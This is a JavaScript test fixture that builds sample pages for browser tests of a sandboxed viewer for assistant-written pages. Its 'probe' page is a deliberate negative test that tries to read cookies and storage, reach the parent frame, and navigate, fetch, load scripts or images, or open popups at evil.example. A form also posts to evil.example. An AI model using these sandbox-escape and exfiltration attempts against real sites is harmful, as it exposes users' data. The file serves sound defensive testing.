// share-pages.mjs: pages of the kinds Manualyst's assistant writes, for the viewer's browser tests: each is
// sealed into an envelope and opened at /s/<id>, inside the sandboxed frame and under the viewer's policy.
// One uses the app's real artifact kit (artifact-kit/, copied from the app's prompts/ at app commit ecd5cd7),
// one loads a library from a CDN the policy names, one has a form that stays on the page, one asks with
// confirm(), one records its canvas and offers the clip as a download, and `probe` is the negative: everything
// the frame must not be able to do, each attempt recorded in window.results for the test to read.
import { readFileSync } from "node:fs";
import { join } from "node:path";

const KIT = join(import.meta.dirname, "artifact-kit");
const page = (title, body, head = "") => `<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><title>${title}</title>${head}</head><body>${body}</body></html>`;

/** A kit page, as lib/artkit.mjs expands <!-- manualyst:kit -->: the kit's stylesheet and script inline. */
export function kitPage() {
  const css = readFileSync(join(KIT, "artifact-kit.css"), "utf8");
  const js = readFileSync(join(KIT, "artifact-kit.js"), "utf8");
  return page(
    "Tire pressures",
    `<main class="mk-page"><h1>Tire pressures</h1>
      <div data-mk-tabs><div data-mk-tab="Front"><p id="front">35 psi</p></div><div data-mk-tab="Rear"><p id="rear">38 psi</p></div></div>
      <details class="mk-acc"><summary>Why it matters</summary><p>Grip and wear.</p></details>
      <p class="mk-src">Source: p. 251</p>
      <button id="inline-handler" onclick="document.body.dataset.clicked = '1'">Tap</button>
      <div class="mk-layout"><nav data-mk-toc></nav><div>
        <section id="front-axle" data-mk-section><h2>Front axle</h2><p>35 psi cold.</p></section>
        <div style="height:2500px"></div>
        <section id="rear-axle" data-mk-section><h2>Rear axle</h2><p>38 psi cold.</p></section>
      </div></div>
    </main>
    <script>${js}</script>
    <script>document.body.dataset.ran = "1"; document.body.dataset.kit = typeof MK; document.body.dataset.evaled = String(eval("6 * 7"));</script>`,
    `<style>${css}</style>`,
  );
}

/** A page that loads a pinned library from cdn.jsdelivr.net and uses it. */
export function cdnPage(libraryUrl) {
  return page("With a library", `<h1>Library</h1><p id="out"></p><script src="${libraryUrl}"></script><script>document.getElementById("out").textContent = String(StandInLib.double(21)); document.body.dataset.lib = StandInLib.version;</script>`);
}

/** A form whose submit handler stays on the page, and one without a handler (the policy must hold it). */
export function formPage() {
  return page(
    "A form",
    `<h1>Trip cost</h1>
     <form id="calc"><label>Miles <input name="miles" value="120"></label><button id="go">Work it out</button></form><p id="answer"></p>
     <form id="bare" action="https://evil.example/collect" method="post"><input name="x" value="1"><button id="leave">Send</button></form>
     <script>
       document.getElementById("calc").addEventListener("submit", (e) => { e.preventDefault(); document.getElementById("answer").textContent = String(Number(e.target.miles.value) * 2); document.body.dataset.submitted = "1"; });
     </script>`,
  );
}

/** A page that asks before it clears something. */
export function confirmPage() {
  return page("A confirm", `<h1>Checklist</h1><button id="clear">Clear the list</button><script>document.getElementById("clear").addEventListener("click", () => { document.body.dataset.answer = String(confirm("Clear the list?")); });</script>`);
}

/** A canvas animation with "Record a clip" (MediaRecorder on canvas.captureStream()) and a plain file download. */
export function recorderPage() {
  return page(
    "A clip",
    `<h1>Pendulum</h1><canvas id="c" width="160" height="120"></canvas>
     <button id="record">Record a clip</button><button id="save">Save the numbers</button><p id="state"></p>
     <script>
       const c = document.getElementById("c"); const g = c.getContext("2d"); let t = 0;
       (function draw() { t++; g.fillStyle = "#123"; g.fillRect(0, 0, 160, 120); g.fillStyle = "#fc0"; g.fillRect(80 + 60 * Math.sin(t / 10), 50, 12, 12); requestAnimationFrame(draw); })();
       const offer = (blob, name) => { const a = document.createElement("a"); a.href = URL.createObjectURL(blob); a.download = name; document.body.append(a); a.click(); };
       const state = (s) => { document.getElementById("state").textContent = s; document.body.dataset.state = s; };
       document.getElementById("save").addEventListener("click", () => offer(new Blob(["miles,cost\\n120,240\\n"], { type: "text/csv" }), "numbers.csv"));
       document.getElementById("record").addEventListener("click", () => {
         try {
           if (typeof MediaRecorder === "undefined" || !c.captureStream) return state("no MediaRecorder");
           const rec = new MediaRecorder(c.captureStream(30)); const parts = [];
           rec.ondataavailable = (e) => e.data.size && parts.push(e.data);
           rec.onerror = () => state("recorder error");
           rec.onstop = () => { const blob = new Blob(parts, { type: rec.mimeType }); state("recorded " + (blob.size > 0 ? "bytes" : "nothing") + " " + rec.mimeType.split(";")[0]); if (blob.size > 0) offer(blob, "clip." + (rec.mimeType.includes("mp4") ? "mp4" : "webm")); };
           rec.start(); state("recording"); setTimeout(() => rec.stop(), 600);
         } catch (e) { state("threw " + e.name); }
       });
     </script>`,
  );
}

/** Links as a written page has them: to another site, to a file beside it, and to a heading further down. */
export function linksPage() {
  return page(
    "Links",
    `<h1>Service notes</h1>
     <p><a id="out" href="https://evil.example/link">The maker's page</a> <a id="beside" href="other.html">Another page</a> <a id="jump" href="#torque">Torque values</a> <a id="top" href="#">Top</a> <a id="named" href="#old%20name">Old anchor</a> <a id="menu" href="javascript:void(0)" onclick="document.body.dataset.menu = String(Number(document.body.dataset.menu || 0) + 1)">Menu</a></p>
     <p><map name="m"><area id="area" shape="rect" coords="0,0,10,10" href="#torque" alt="Torque values"></map><img usemap="#m" alt="" width="10" height="10" src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==">
        <svg width="20" height="20" role="img" aria-label="Torque values"><a href="#torque"><rect id="svgrect" width="20" height="20"></rect></a></svg></p>
     <div style="height:3000px"></div><h2 id="torque">Torque values</h2><div style="height:1500px"></div><a name="old name">Named the old way</a><div style="height:1500px"></div>
     <script>
       document.addEventListener("securitypolicyviolation", (e) => (document.body.dataset.violation = e.effectiveDirective + " " + e.blockedURI));
       document.body.dataset.mode = document.compatMode;
       document.body.dataset.baseTarget = document.querySelector("base") ? document.querySelector("base").target : "none";
       document.body.dataset.scripts = String(document.scripts.length);
       document.body.dataset.alive = "1";
       addEventListener("hashchange", () => (document.body.dataset.hash = location.hash));
     </script>`,
  );
}

/**
 * The negative. On load it tries what a shared page must not reach and records each outcome in window.results;
 * window.attempt(name) runs the ones that need a moment of their own (a navigation, a popup, a request).
 */
export function probePage(apiBase) {
  return page(
    "Probe",
    `<h1 id="probe-heading">Probe</h1>
     <script>
       const results = (window.results = { violations: [], loaded: {} });
       document.addEventListener("securitypolicyviolation", (e) => results.violations.push(e.effectiveDirective + " " + e.blockedURI));
       const attempt = (fn) => { try { const v = fn(); return v === undefined ? "ok" : v; } catch (e) { return "threw " + e.name; } };
       results.inline = "ran";
       results.domain = attempt(() => { document.domain = "manualyst.com"; });
       results.domainValue = attempt(() => String(document.domain));
       results.localStorage = attempt(() => { localStorage.setItem("x", "1"); });
       results.sessionStorage = attempt(() => { sessionStorage.setItem("x", "1"); });
       results.cookieRead = attempt(() => "read " + JSON.stringify(document.cookie));
       results.cookieWrite = attempt(() => { document.cookie = "a=1"; });
       results.indexedDB = attempt(() => { indexedDB.open("x"); });
       results.origin = attempt(() => String(window.origin));
       results.baseURI = attempt(() => String(document.baseURI));
       results.referrer = attempt(() => "referrer " + JSON.stringify(document.referrer));
       results.href = attempt(() => String(location.href));
       results.parentHref = attempt(() => String(parent.location.href));
       results.parentDocument = attempt(() => String(parent.document.title));
       results.topNavigate = attempt(() => { top.location = "https://evil.example/top"; });
       results.frameElement = attempt(() => String(window.frameElement));
       results.parentHistory = attempt(() => "state " + JSON.stringify(parent.history.state));
       // Every address the page can read or work out: none may hold the link's key.
       results.readable = attempt(() => [document.baseURI, document.URL, document.documentURI, location.href, document.referrer, new URL("x", document.baseURI).href, Object.assign(document.createElement("a"), { href: "" }).href, String(location.ancestorOrigins ? Array.from(location.ancestorOrigins) : ""), String(self.name), String(document.querySelector("base") && document.querySelector("base").href)].join(" | "));
       window.attempt = {
         fetchOther: () => fetch("https://evil.example/data").then(() => "fetched", (e) => "rejected " + e.name),
         fetchApi: () => fetch(${JSON.stringify(apiBase)} + "/shares/q7Xb2LmN9pRtVw3yZa1cEf").then((r) => "answered " + r.status, (e) => "rejected " + e.name),
         fetchSite: () => fetch("/robots.txt").then((r) => "answered " + r.status, (e) => "rejected " + e.name),
         script: () => new Promise((done) => { const s = document.createElement("script"); s.src = "https://evil.example/x.js"; s.onload = () => done("loaded"); s.onerror = () => done("blocked"); document.head.append(s); }),
         image: () => new Promise((done) => { const i = new Image(); i.onload = () => done("loaded"); i.onerror = () => done("blocked"); i.src = "https://evil.example/pixel.png"; }),
         worker: () => new Promise((done) => { try { const w = new Worker(URL.createObjectURL(new Blob(["postMessage('hi')"], { type: "text/javascript" }))); w.onmessage = (e) => done("worker said " + e.data); w.onerror = () => done("worker error"); setTimeout(() => done("worker silent"), 3000); } catch (e) { done("threw " + e.name); } }),
         popup: () => attempt(() => (window.open("https://evil.example/popup") ? "opened" : "refused")),
         navigateSelf: () => { location.href = "https://evil.example/self"; return "asked"; },
         navigateSite: () => { location.href = "/privacy"; return "asked"; },
       };
     </script>`,
  );
}
